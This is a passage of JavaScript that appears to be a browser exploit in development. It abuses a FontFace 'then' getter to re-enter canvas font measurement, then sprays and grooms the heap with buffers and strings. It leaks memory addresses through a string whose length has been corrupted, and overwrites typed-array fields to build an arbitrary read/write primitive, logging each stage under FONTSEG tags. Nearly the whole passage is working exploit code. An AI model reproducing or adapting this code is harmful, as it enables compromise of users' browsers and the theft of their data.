            foundView = [clo, chi];
            viewOff = co;
          }
        }
        if (candLines.length < 8) candLines.push(line);
      }
      sb(
        'FONTSEG_S2_PROPS',
        'who=' + label + '|n=' + candTotal + '|' + candLines.join(';').slice(0, 1400),
      );
      if (!foundView && slot0Off >= 0) {
        var sv = sr2R64(slot0Off + 16);
        var sl = sr2R64(slot0Off + 24);
        var sb0 = sr2R64(slot0Off + 32);
        var sm = sr2R8(slot0Off + 40);
        sb(
          'FONTSEG_S2_SLOT0VIEW',
          'who=' + label +
            '|vec=' + sr2Ptr(sv[0], sv[1]) +
            '|len=' + sr2Ptr(sl[0], sl[1]) +
            '|bo=' + sr2Ptr(sb0[0], sb0[1]) +
            '|mode=' + sm,
        );
        if (sm === 0x58 && sl[0] === 0x40 && sl[1] === 0 && sb0[0] === 0 && sb0[1] === 0) {
          foundView = [slot0[0], slot0[1]];
          viewOff = slot0Off;
        }
      }
      if (!foundView && (slot0[0] !== 0 || slot0[1] !== 0)) {
        var sLo = slot0[0] >>> 0;
        var sHi = slot0[1] >>> 0;
        if ((sLo & 0xf) === 0 && sHi !== 0 && sHi < 0x10000) foundView = [sLo, sHi];
      }
      if (foundView) {
        sb(
          'FONTSEG_S2_VIEW',
          'who=' + label + '|found=1|ptr=' + sr2Ptr(foundView[0], foundView[1]) + '|off=' + viewOff,
        );
      } else {
        sb('FONTSEG_S2_VIEW', 'who=' + label + '|found=0');
      }
      return foundView;
    }
    try {
      sb('FONTSEG_SREAD2', 'start|spray=' + sprayCount + '|sprayAt=' + sprayAt);
      sb('FONTSEG_S2_EARLY', 'arrs=' + window.__rcTarget.arrs.length + '|target=1');
      var face0 = new FontFace('RC0Fam', 'local(Arial)');
      sr2HookFace(face0);
      document.fonts.add(face0);
      var w0 = sr2Trigger(0, 'RC0Fam', 'zero', 0, 0, 1);
      var bufs0 = sr.sprays[0];
      var s0 = scanBuffers(bufs0, 'FONTSEG_S0SCAN', true);
      sb(
        'FONTSEG_S0_META',
        'w=' + w0 + '|hits=' + s0.hits + '|idx=' + s0.index + '|base_lo=' + hex32(s0.baseLo) + '|base_hi=' + hex32(s0.baseHi) + '|acc_lo=' + hex32(s0.accLo) + '|acc_hi=' + hex32(s0.accHi),
      );
      if (s0.index < 0) {
        sb('FONTSEG_SREAD2', 'stage0=miss');
        return;
      }
      var winBuf = bufs0[s0.index];
      var winView = new Uint8Array(winBuf);
      window.__rcWin = { buf: winBuf, view: winView };
      window.__rcKeep.push(winBuf);
      window.__rcKeep.push(winView);
      var marker = [
        0x52, 0x43, 0x32, 0x4d, 0x41, 0x52, 0x4b, 0x31,
        s0.baseLo & 255, (s0.baseLo >>> 8) & 255, (s0.baseLo >>> 16) & 255, (s0.baseLo >>> 24) & 255,
        s0.baseHi & 255, (s0.baseHi >>> 8) & 255, (s0.baseHi >>> 16) & 255, (s0.baseHi >>> 24) & 255,
      ];
      for (var mi = 0; mi < 16; mi++) winView[mi] = marker[mi];
      sb('FONTSEG_S0_MARK', 'marker=' + hex32(s0.baseLo) + ':' + hex32(s0.baseHi));
      var face1 = new FontFace('RC1Fam', 'local(Arial)');
      sr2HookFace(face1);
      document.fonts.add(face1);
      var w1 = sr2Trigger(1, 'RC1Fam', 'strings', 0, 0, 1);
      var strs1 = sr.strings[1];
      var s1 = scanStrings(strs1, 'FONTSEG_S1SCAN', true);
      sb(
        'FONTSEG_S1_META',
        'w=' + w1 + '|hits=' + s1.hits + '|idx=' + s1.index + '|off=' + s1.off + '|self_lo=' + hex32(s1.selfLo) + '|self_hi=' + hex32(s1.selfHi) + '|acc_lo=' + hex32(s1.accLo) + '|acc_hi=' + hex32(s1.accHi),
      );
      if (s1.index < 0) {
        sb('FONTSEG_SREAD2', 'stage1=miss');
        return;
      }
      sr2CSSFace('RC2Fam', '');
      var w2 = sr2Trigger(2, 'RC2Fam', 'fake', s1.selfLo, s1.selfHi, 1);
      var hitStr = strs1[s1.index];
      var readLen = 0;
      try {
        readLen = hitStr.length;
      } catch (lenError) {
        readLen = -1;
      }
      sb('FONTSEG_S2_META', 'w=' + w2 + '|len=' + readLen + '|bufs=' + (sr.sprays[2] ? sr.sprays[2].length : 0));
      if (readLen !== 0x7fffffff) {
        sb('FONTSEG_SREAD2', 'stage2=miss|len=' + readLen);
        return;
      }
      var scanLimit = 32 * 1024 * 1024;
      var moff = sr2FindMarker(hitStr, marker, scanLimit);
      if (moff < 0) {
        sb('FONTSEG_S2_ANCHOR', 'found=0|limit=' + scanLimit);
        return;
      }
      var acc2 = sr2Sub(s0.baseLo, s0.baseHi, moff);
      sb(
        'FONTSEG_S2_ANCHOR',
        'found=1|moff=' + moff + '|acc2_lo=' + hex32(acc2[0]) + '|acc2_hi=' + hex32(acc2[1]) + '|b_lo=' + hex32(s0.baseLo) + '|b_hi=' + hex32(s0.baseHi) + '|magic=' + magicCount,
      );
      winLo = acc2[0];
      winHi = acc2[1];
      winSize = moff + 848;
      var winEnd = addWords(winLo, winHi, winSize);
      sb(
        'FONTSEG_S2_WIN',
        'size=' + winSize + '|lo=' + sr2Ptr(winLo, winHi) + '|end=' + sr2Ptr(winEnd[0], winEnd[1]),
      );
      var magicInfo = sr2AnalyzeMagic('s2');
      if (!magicInfo) {
        sb('FONTSEG_S2_RESULT', 'ok=0|reason=no_magic');
        return;
      }
      var lensEntry = magicInfo.lens;
      var lensView = targetViews[lensEntry.gid];
      var lensVal = sr2AddrVal(lensEntry.lo, lensEntry.hi);
      var probeEntry = magicInfo.groups[0];
      var probeArr = window.__rcTarget.arrs[probeEntry.arrId];
      var probeHit = probeEntry.hitOff;
      var sharedBuf = new ArrayBuffer(64);
      window.__rcKeep.push(sharedBuf);
      var testView = new Uint8Array(sharedBuf);
      window.__rcKeep.push(testView);
      var beforeA = sr2Raw32(hitStr, probeHit);
      var beforeLo = sr2Raw32(hitStr, probeHit + 8);
      var beforeHi = sr2Raw32(hitStr, probeHit + 12);
      probeArr[0] = 0x12345678;
      probeArr[1] = testView;
      var afterA = sr2Raw32(hitStr, probeHit);
      var afterTag = sr2Raw32(hitStr, probeHit + 4);
      var afterLo = sr2Raw32(hitStr, probeHit + 8);
      var afterHi = sr2Raw32(hitStr, probeHit + 12);
      sb(
        'FONTSEG_S2_PROBE',
        'beforeA=' + hex32(beforeA) +
          '|beforeSlot=' + sr2Ptr(beforeLo, beforeHi) +
          '|afterA=' + hex32(afterA) +
          '|afterTag=' + hex32(afterTag) +
          '|afterSlot=' + sr2Ptr(afterLo, afterHi),
      );
      var sampleViews = [];
      var groomHolder = [];
      window.__rcTarget.groom = groomHolder;
      window.__rcTarget.samples = sampleViews;
      for (var gb = 0; gb < 16; gb++) {
        for (var gi = 0; gi < 512; gi++) groomHolder.push(new Uint8Array(sharedBuf));
        var sv = groomHolder[groomHolder.length - 1];
        probeArr[1] = sv;
        var slo = sr2Raw32(hitStr, probeHit + 8);
        var shi = sr2Raw32(hitStr, probeHit + 12);
        sampleViews.push({ view: sv, lo: slo, hi: shi });
        sb(
          'FONTSEG_S2_VGROOM',
          'batch=' + gb + '|views=' + groomHolder.length + '|sample=' + sr2Ptr(slo, shi),
        );
      }
      sb(
        'FONTSEG_S3_START',
        'lens_gid=' + lensEntry.gid + '|lens=' + sr2Ptr(lensEntry.lo, lensEntry.hi) + '|groups=' + magicInfo.groups.length,
      );
      var t3 = addWords(lensEntry.lo, lensEntry.hi, 8);
      sr2CSSFace('RCS3Fam', 'U+0-0, U+100-10FFFF');
      var w3 = sr2Trigger(3, 'RCS3Fam', 'fake', t3[0], t3[1], 2);
      var bo3 = 0;
      var len3 = 0;
      try {
        bo3 = lensView.byteOffset;
        len3 = lensView.length;
      } catch (s3e) {
        sb(
          'FONTSEG_S3_ERR',
          'stage=read|name=' + encodeURIComponent(s3e.name) + '|msg=' + encodeURIComponent(String(s3e.message || '').slice(0, 100)),
        );
        return;
      }
      var p3Val = Number(bo3);
      var p3Lo = p3Val >>> 0;
      var p3Hi = Math.floor(p3Val / 4294967296) >>> 0;
      sb(
        'FONTSEG_S3_META',
        'w=' + w3 +
          '|gid=' + lensEntry.gid +
          '|obj=' + sr2Ptr(lensEntry.lo, lensEntry.hi) +
          '|len=' + String(len3) +
          '|bo=' + String(bo3) +
          '|p3=' + sr2Ptr(p3Lo, p3Hi),
      );
      if (!(p3Val > 0) || !(len3 > 4294967295)) {
        sb('FONTSEG_S3_FAIL', 'reason=corrupt|len=' + String(len3) + '|bo=' + String(bo3));
        return;
      }
      var postLen = 0;
      var postMark = 0;
      var postSlotLo = 0;
      var postSlotHi = 0;
      try {
        postLen = hitStr.length;
        postMark = sr2Byte(hitStr, moff);
        postSlotLo = sr2Raw32(hitStr, probeHit + 8);
        postSlotHi = sr2Raw32(hitStr, probeHit + 12);
      } catch (ePost) {}
      sb(
        'FONTSEG_S3_POST',
        'len=' + postLen + '|mark=' + postMark + '|slot1=' + sr2Ptr(postSlotLo, postSlotHi),
      );
      var bestB = null;
      for (var bi2 = 0; bi2 < magicInfo.groups.length; bi2++) {
        var ge = magicInfo.groups[bi2];
        if (ge.gid === lensEntry.gid) continue;
        var gval = sr2AddrVal(ge.lo, ge.hi);
        if (gval >= p3Val && (!bestB || gval > sr2AddrVal(bestB.lo, bestB.hi))) {
          bestB = { view: targetViews[ge.gid], lo: ge.lo, hi: ge.hi, gid: ge.gid, arrId: ge.arrId, hitOff: ge.hitOff, src: 'magic' };
        }
      }
      if (!bestB) {
        for (var si = 0; si < sampleViews.length; si++) {
          var se = sampleViews[si];
          var sval = sr2AddrVal(se.lo, se.hi);
          if (sval >= p3Val && (!bestB || sval > sr2AddrVal(bestB.lo, bestB.hi))) {
            bestB = { view: se.view, lo: se.lo, hi: se.hi, gid: -1, arrId: -1, hitOff: probeHit, src: 'pregroom' + si };
          }
        }
      }
      if (!bestB && postLen === 0x7fffffff && postMark === 0x52) {
        for (var gb2 = 0; gb2 < 8 && !bestB; gb2++) {
          for (var gi2 = 0; gi2 < 512; gi2++) groomHolder.push(new Uint8Array(sharedBuf));
          var sv2 = groomHolder[groomHolder.length - 1];
          probeArr[1] = sv2;
          var slo2 = sr2Raw32(hitStr, probeHit + 8);
          var shi2 = sr2Raw32(hitStr, probeHit + 12);
          var sval2 = sr2AddrVal(slo2, shi2);
          sb(
            'FONTSEG_S3_VGROOM',
            'batch=' + gb2 +
              '|views=' + groomHolder.length +
              '|sample=' + sr2Ptr(slo2, shi2) +
              '|p3=' + sr2Ptr(p3Lo, p3Hi) +
              '|delta=' + (sval2 - p3Val),
          );
          if (sval2 >= p3Val) {
            bestB = { view: sv2, lo: slo2, hi: shi2, gid: -1, arrId: -1, hitOff: probeHit, src: 'postgroom' + gb2 };
          }
        }
      }
      if (!bestB) {
        sb(
          'FONTSEG_S3_NOB',
          'p3=' + sr2Ptr(p3Lo, p3Hi) +
            '|max=' + sr2Ptr(magicInfo.max.lo, magicInfo.max.hi) +
            '|lens=' + sr2Ptr(lensEntry.lo, lensEntry.hi) +
            '|post=' + postLen + ':' + postMark +
            '|reason=groom_exhausted',
        );
        return;
      }
      var bView = bestB.view;
      var bVal = sr2AddrVal(bestB.lo, bestB.hi);
      sb(
        'FONTSEG_S3_PICKB',
        'src=' + bestB.src + '|gid=' + bestB.gid + '|ptr=' + sr2Ptr(bestB.lo, bestB.hi) + '|delta=' + (bVal - p3Val) + '|arrId=' + bestB.arrId + '|hitOff=' + bestB.hitOff,
      );
      function s3AIndex(lo, hi) {
        return sr2AddrVal(lo, hi) - p3Val;
      }
      function s3Put64(lo, hi, valLo, valHi) {
        var idx = s3AIndex(lo, hi);
        if (idx < 0 || idx + 8 > len3) return -1;
        for (var k = 0; k < 8; k++) {
          var bv = k < 4 ? ((valLo >>> 0) >>> (k * 8)) & 255 : ((valHi >>> 0) >>> ((k - 4) * 8)) & 255;
          lensView[idx + k] = bv;
        }
        return idx;
      }
      var bLenAddr = addWords(bestB.lo, bestB.hi, 24);
      var bBoAddr = addWords(bestB.lo, bestB.hi, 32);
      var bVecAddr = addWords(bestB.lo, bestB.hi, 16);
      var iLen = s3Put64(bLenAddr[0], bLenAddr[1], 0x7fffffff, 0);
      var iBo = s3Put64(bBoAddr[0], bBoAddr[1], 0, 0);
      var iVec = s3Put64(bVecAddr[0], bVecAddr[1], bestB.lo, bestB.hi);
      sb(
        'FONTSEG_S3_BFIELDS',
        'iLen=' + iLen + '|iBo=' + iBo + '|iVec=' + iVec + '|bLen=' + sr2Ptr(bLenAddr[0], bLenAddr[1]),
      );
      if (iLen < 0 || iBo < 0 || iVec < 0) return;
      var selfBytes = '';
      try {
        for (var rb = 0; rb < 48; rb++) {
          var hb = (bView[rb] & 255).toString(16);
          selfBytes += hb.length < 2 ? '0' + hb : hb;
        }
      } catch (rbe) {
        selfBytes = 'ERR';
      }
      sb('FONTSEG_S3_BHEAD', 'hex=' + selfBytes);
      var iVec2 = s3Put64(bVecAddr[0], bVecAddr[1], s0.baseLo, s0.baseHi);
      var before800 = 0;
      try {
        before800 = winView[800] & 255;
      } catch (eW) {}
      try {
        bView[800] = 0x5a;
      } catch (eBW) {
        sb('FONTSEG_S3_BWERR', 'msg=' + encodeURIComponent(String(eBW.message || '').slice(0, 80)));
      }
      var after800 = 0;
      var bRead0 = 0;
      try {
        after800 = winView[800] & 255;
        bRead0 = bView[0] & 255;
      } catch (eR) {}
      sb('FONTSEG_S3_ARW', 'iVec2=' + iVec2 + '|before=' + before800 + '|after=' + after800 + '|marker0=' + bRead0);
      sb(
        'FONTSEG_S2_RESULT',
        'ok=1|arw_probe=1|lens=' + sr2Ptr(lensEntry.lo, lensEntry.hi) + '|p3=' + sr2Ptr(p3Lo, p3Hi) + '|B=' + sr2Ptr(bestB.lo, bestB.hi),
      );
    } catch (e2) {
      sb('FONTSEG_SREAD2', 'err=' + encodeURIComponent(e2.name) + '|msg=' + encodeURIComponent(String(e2.message || '').slice(0, 120)));
    }
    return;
  }
  var hits = 0;
  var reentered = false;
  var reentries = 0;
  var armed = false;

  function runNested(family, mode, thisStage) {
    var localSprayed = 0;
    for (var sizeIndex = 0; sizeIndex < 40; sizeIndex++) {
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=canvas|stage=' + thisStage);
      var c = document.createElement('canvas');
      c.width = 10;
      c.height = 10;
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=ctx|stage=' + thisStage);
      var context = c.getContext('2d');
      if (!context) break;
      var fontText = 110 + sizeIndex * 10 + '% ' + family;
      if (sizeIndex === 0)
        sb('FONTSEG_STEP', 'i=0|s=setfont|font=' + encodeURIComponent(fontText) + '|stage=' + thisStage);
      context.font = fontText;
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=setfont_done|stage=' + thisStage);
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=measure|stage=' + thisStage);
      var width = context.measureText('a').width;
      if (sizeIndex === 0)
        sb('FONTSEG_STEP', 'i=0|s=measure_done|w=' + width + '|stage=' + thisStage);
      reentries++;
      if (
        sprayCount > 0 &&
        sizeIndex === sprayAt &&
        (mode === 'zero' || mode === 'fake' || mode === 'strings')
      ) {
        if (mode === 'fake') {
          stage2Buffers = allocateSpray(sprayCount, stage2TargetLo, stage2TargetHi, true);
        } else if (mode === 'strings') {
          stage1Strings = allocateStringSpray(sprayCount);
        } else {
          stage1Buffers = allocateSpray(sprayCount, 0, 0, false);
        }
        localSprayed = sprayCount;
        sprayed = sprayCount;
        break;
      }
      sb('FONTSEG_ITER_DONE', 'i=' + sizeIndex + '|w=' + width + '|reentries=' + reentries + '|stage=' + thisStage);
      if ((sizeIndex % 10) === 9) {
        b('FONTSEG_PROGRESS', 'reentries=' + reentries + '|groom=' + groomCount + '|stage=' + thisStage);
      }
    }
    return localSprayed;
  }

  try {
    var face = new FontFace('MyTestFam', 'local(Arial)');
    face.loaded;
    document.fonts.add(face);
    sb('FONTSEG_ARMED', 'face_status=' + encodeURIComponent(face.status) + '|groom=' + groomCount);

    if (groomCount > 0) {
      var styles = ['normal', 'italic'];
      var stretches = [
        'ultra-condensed',
        'extra-condensed',
        'condensed',
        'semi-condensed',
        'normal',
        'semi-expanded',
        'expanded',
        'extra-expanded',
        'ultra-expanded',
      ];
      var weights = ['100', '200', '300', '400', '500', '600', '700', '800', '900'];
      var made = 0;
      var valid = 0;
      var bad = 0;
      var lastShorthand = '';
      for (var si = 0; si < styles.length && made < groomCount; si++) {
        for (var sti = 0; sti < stretches.length && made < groomCount; sti++) {
          for (var wi = 0; wi < weights.length && made < groomCount; wi++) {
            var shorthand =
              styles[si] + ' ' + stretches[sti] + ' ' + weights[wi] + ' 10px MyTestFam';
            lastShorthand = shorthand;
            made++;
            try {
              document.fonts.check(shorthand, 'a');
              valid++;
            } catch (groomError) {
              bad++;
            }
          }
        }
      }
      sb(
        'FONTSEG_GROOM',
        'asked=' +
          groomCount +
          '|made=' +
          made +
          '|valid=' +
          valid +
          '|bad=' +
          bad +
          '|last=' +
          encodeURIComponent(lastShorthand),
      );
    }

    Object.defineProperty(FontFace.prototype, 'then', {
      configurable: true,
      get: function () {
        if (!armed) return undefined;
        if (reentered) {
          hits++;
          b('FONTSEG_NESTED_THEN', 'hits=' + hits);
          return undefined;
        }
        reentered = true;
        hits++;
        var thisStage = stage;
        sb(
          'FONTSEG_THEN',
          'hits=' +
            hits +
            '|armed=' +
            (armed ? 1 : 0) +
            '|reentered=0|variant=' +
            variant +
            '|stage=' +
            thisStage +
            '|groom=' +
            groomCount,
        );
        try {
          if (variant === 'same') {
            b('FONTSEG_SAME', 'start');
            var c0 = document.createElement('canvas');
            c0.width = 10;
            c0.height = 10;
            var ctx0 = c0.getContext('2d');
            ctx0.font = '10px MyTestFam';
            var w0 = ctx0.measureText('a').width;
            sb('FONTSEG_SAME', 'done|w=' + w0 + '|hits=' + hits);
            reentered = false;
            return undefined;
          }
          sb(
            'FONTSEG_NEST_START',
            'variant=' +
              variant +
              '|stage=' +
              thisStage +
              '|groom=' +
              groomCount,
          );
          var gotSpray = 0;
          if ((variant === 'awtest' || variant === 'sread') && thisStage === 2) {
            gotSpray = runNested('MyTestFam2', 'fake', 2);
          } else if (variant === 'sread' && thisStage === 1) {
            gotSpray = runNested('MyTestFam', 'strings', 1);
          } else {
            gotSpray = runNested('MyTestFam', 'zero', thisStage);
          }
          if (!gotSpray)
            sb(
              'FONTSEG_REENTERED',
              'reentries=' +
                reentries +
                '|hits=' +
                hits +
                '|groom=' +
                groomCount +
                '|stage=' +
                thisStage,
            );
        } catch (error) {
          sb(
            'FONTSEG_REENTER_ERR',
            'stage=' +
              thisStage +
              '|name=' +
              encodeURIComponent(error.name) +
              '|msg=' +
              encodeURIComponent(String(error.message || '').slice(0, 120)),
          );
        }
        reentered = false;
        if (!sprayed) sb('FONTSEG_RETURN', 'ok|reentries=' + reentries + '|groom=' + groomCount);
        return undefined;
      },
    });

    var canvas = document.createElement('canvas');
    canvas.width = 10;
    canvas.height = 10;
    var ctx = canvas.getContext('2d');
    stage = 1;
    armed = true;
    ctx.font = '100% MyTestFam';
    sb('FONTSEG_OUTER_SET', 'font=100%|hits=' + hits + '|groom=' + groomCount + '|stage=1');
    var width = ctx.measureText('a').width;
    armed = false;
    var scanHits = -1;
    var stage1Result = null;
    if (sprayed > 0) {
      if (variant === 'sread') {
        stage1Result = scanStrings(stage1Strings, 'FONTSEG_SSCAN', true);
      } else {
        stage1Result = scanBuffers(stage1Buffers, 'FONTSEG_SCAN', true);
      }
      scanHits = stage1Result.hits;
    }
    sb(
      'FONTSEG_AFTER',
      'width=' +
        width +
        '|hits=' +
        hits +
        '|reentries=' +
        reentries +
        '|groom=' +
        groomCount +
        '|sprayed=' +
        sprayed +
        '|scanHits=' +
        scanHits,
    );

    if (variant === 'awtest') {
      if (!stage1Result || stage1Result.index < 0) {
        sb(
          'FONTSEG_AWTEST',
          'stage1=miss|bufs=' + (stage1Buffers ? stage1Buffers.length : 0) + '|scanHits=' + scanHits,
        );
      } else {
        var target = addWords(stage1Result.baseLo, stage1Result.baseHi, WRITE_OFFSET);
        stage2TargetLo = target[0];
        stage2TargetHi = target[1];
        sb(
          'FONTSEG_AW_PREP',
          'idx=' +
            stage1Result.index +
            '|bucket=' +
            stage1Result.bucket +
            '|base_lo=' +
            hex32(stage1Result.baseLo) +
            '|base_hi=' +
            hex32(stage1Result.baseHi) +
            '|target_lo=' +
            hex32(stage2TargetLo) +
            '|target_hi=' +
            hex32(stage2TargetHi) +
            '|off=' +
            WRITE_OFFSET,
        );
        var face2 = new FontFace('MyTestFam2', 'local(Arial)', { unicodeRange: 'U+0041-005A' });
        face2.loaded;
        document.fonts.add(face2);
        sb(
          'FONTSEG_AW_ARMED',
          'status=' +
            encodeURIComponent(face2.status) +
            '|range=' +
            encodeURIComponent(face2.unicodeRange) +
            '|stage=2',
        );
        stage = 2;
        var canvas2 = document.createElement('canvas');
        canvas2.width = 10;
        canvas2.height = 10;
        var ctx2 = canvas2.getContext('2d');
        armed = true;
        ctx2.font = '100% MyTestFam2';
        sb('FONTSEG_AW_OUTER_SET', 'font=100%25%20MyTestFam2|hits=' + hits + '|stage=2');
        var width2 = ctx2.measureText('A').width;
        armed = false;
        sb(
          'FONTSEG_AW_AFTER',
          'w=' +
            width2 +
            '|hits=' +
            hits +
            '|reentries=' +
            reentries +
            '|stage=2|sprayed2=' +
            (stage2Buffers ? stage2Buffers.length : 0),
        );
        if (stage2Buffers) {
          var u1 = new Uint32Array(stage1Buffers[stage1Result.index]);
          var wo = WRITE_OFFSET >>> 2;
          var w0 = u1[wo];
          var w1 = u1[wo + 1];
          var w2 = u1[wo + 2];
          var w3 = u1[wo + 3];
          var ok = w0 === 0x41 && w1 === 0x5a && (w2 !== 0 || w3 !== 0);
          sb(
            'FONTSEG_AWVERIFY',
            'ok=' +
              (ok ? 1 : 0) +
              '|from=' +
              hex32(w0) +
              '|to=' +
              hex32(w1) +
              '|acc_lo=' +
              hex32(w2) +
              '|acc_hi=' +
              hex32(w3) +
              '|target_lo=' +
              hex32(stage2TargetLo) +
              '|target_hi=' +
              hex32(stage2TargetHi),
          );
        } else {
          sb('FONTSEG_AWVERIFY', 'ok=0|reason=nospray');
        }
      }
    }

    if (variant === 'sread') {
      if (!stage1Result || stage1Result.index < 0) {
        sb(
          'FONTSEG_SREAD',
          'stage1=miss|strings=' + (stage1Strings ? stage1Strings.length : 0) + '|scanHits=' + scanHits,
        );
      } else {
        stage2TargetLo = stage1Result.selfLo;
        stage2TargetHi = stage1Result.selfHi;
        sb(
          'FONTSEG_SREAD_PREP',
          'idx=' +
            stage1Result.index +
            '|bucket=' +
            stage1Result.bucket +
            '|off=' +
            stage1Result.off +
            '|self_lo=' +
            hex32(stage1Result.selfLo) +
            '|self_hi=' +
            hex32(stage1Result.selfHi) +
            '|target_lo=' +
            hex32(stage2TargetLo) +
            '|target_hi=' +
            hex32(stage2TargetHi) +
            '|acc_lo=' +
            hex32(stage1Result.accLo) +
            '|acc_hi=' +
            hex32(stage1Result.accHi),
        );
        var sface = new FontFace('MyTestFam2', 'local(Arial)', { unicodeRange: 'U+8000-40000' });
        sface.loaded;
        document.fonts.add(sface);
        sb(
          'FONTSEG_SREAD_ARMED',
          'status=' +
            encodeURIComponent(sface.status) +
            '|range=' +
            encodeURIComponent(sface.unicodeRange) +
            '|stage=2',
        );
        stage = 2;
        var scanvas = document.createElement('canvas');
        scanvas.width = 10;
        scanvas.height = 10;
        var sctx = scanvas.getContext('2d');
        armed = true;
        sctx.font = '100% MyTestFam2';
        sb('FONTSEG_SREAD_OUTER_SET', 'font=100%25%20MyTestFam2|hits=' + hits + '|stage=2');
        var swidth = sctx.measureText('A').width;
        armed = false;
        sb(
          'FONTSEG_SREAD_AFTER',
          'w=' +
            swidth +
            '|hits=' +
            hits +
            '|reentries=' +
            reentries +
            '|stage=2|sprayed2=' +
            (stage2Buffers ? stage2Buffers.length : 0),
        );
        var writeIndex = -1;
        var writeBucket = -1;
        if (stage2Buffers) {
          for (var wi2 = 0; wi2 < stage2Buffers.length && writeIndex < 0; wi2++) {
            var uw = new Uint32Array(stage2Buffers[wi2]);
            for (var bi2 = 0; bi2 < VALUE_OFFSETS.length; bi2++) {
              var wo2 = VALUE_OFFSETS[bi2] >>> 2;
              if (
                uw[wo2] === stage2TargetLo &&
                uw[wo2 + 1] === stage2TargetHi &&
                uw[wo2 + 2] === 1 &&
                uw[wo2 + 3] === 1
              ) {
                writeIndex = wi2;
                writeBucket = bi2;
                break;
              }
            }
          }
        }
        var hitStr = stage1Strings[stage1Result.index];
        var readLen = 0;
        try {
          readLen = hitStr.length;
        } catch (lenError) {
          readLen = -1;
        }
        sb(
          'FONTSEG_SREAD_META',
          'idx=' +
            stage1Result.index +
            '|bucket=' +
            stage1Result.bucket +
            '|off=' +
            stage1Result.off +
            '|self_lo=' +
            hex32(stage1Result.selfLo) +
            '|self_hi=' +
            hex32(stage1Result.selfHi) +
            '|acc_lo=' +
            hex32(stage1Result.accLo) +
            '|acc_hi=' +
            hex32(stage1Result.accHi) +
            '|len=' +
            readLen +
            '|w2idx=' +
            writeIndex +
            '|w2bucket=' +
            writeBucket,
        );
        if (readLen === 0x40000) {
          for (var chunk = 0; chunk < 3; chunk++) {
            var out = [];
            var missing = false;
            for (var w = 0; w < 32; w++) {
              var base = (chunk * 32 + w) * 4;
              var c0 = hitStr.charCodeAt(base);
              var c1 = hitStr.charCodeAt(base + 1);
              var c2 = hitStr.charCodeAt(base + 2);
              var c3 = hitStr.charCodeAt(base + 3);
              if (c0 !== c0 || c1 !== c1 || c2 !== c2 || c3 !== c3) {
                missing = true;
                break;
              }
              out.push(
                hex32(((c0 & 255) | ((c1 & 255) << 8) | ((c2 & 255) << 16) | ((c3 & 255) << 24)) >>> 0),
              );
            }
            sb('FONTSEG_ACC' + chunk, missing ? 'NaN' : out.join(''));
          }
        } else {
          sb('FONTSEG_ACC0', 'len_mismatch|len=' + readLen);
        }
      }
    }
  } catch (outer) {
    sb(
      'FONTSEG_ERR',
      'name=' +
        encodeURIComponent(outer.name) +
        '|msg=' +
        encodeURIComponent(String(outer.message || '').slice(0, 120)),
    );
  }
})();
